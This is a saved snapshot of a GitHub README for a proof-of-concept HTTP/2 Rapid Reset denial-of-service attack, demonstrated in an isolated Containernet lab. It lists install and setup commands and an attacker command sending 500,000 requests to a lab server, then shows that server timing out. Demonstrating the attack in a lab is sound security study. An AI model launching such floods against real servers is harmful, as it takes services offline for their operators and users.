# Snapshot locale PoC · ReGeLePuMa/HTTP-2-Rapid-Reset-DDos

- URL originale: https://github.com/ReGeLePuMa/HTTP-2-Rapid-Reset-DDos
- Preso il: 2026-12-28
- Tipo: README / metadati (repository oltre il limite ZIP locale)

## README

# HTTP/2 Rapid Reset DoS Attack

## Description

This project demonstrates the HTTP/2 Rapid Reset Denial of Service (DoS) attack using a custom network topology created with Containernet. The attack exploits vulnerabilities in the HTTP/2 protocol to overwhelm a target server, rendering it unresponsive.

## Topology

![topology](https://i.imgur.com/hompm31.png)

## Installation

To install the necessary packages, run the following commands:

```bash
./install.sh
```

To change the default installation directory, you can modify the `INSTALL_DIR` variable like so:

```bash
INSTALL_DIR=/custom/path ./install.sh
```

## Usage

To start the infrastructure, run the following commands:

```bash
source ~/.containernet/containernet/venv/bin/activate
sudo -E env PATH=$PATH ./topo.py
```

To start the attack, execute the following command in the attacker container:

```bash
./attacker -url='https://modern.art:443/api' -requests=500000
```

After a few moments, when you try to access the website using `curl`, it becomes unresponsive.

```
root@attacker:/attacker# curl -k https://modern.art/
curl: (28) SSL connection timeout
```

To stop the infrastructure, simply enter `exit` in the terminal where `topo.py` is running.
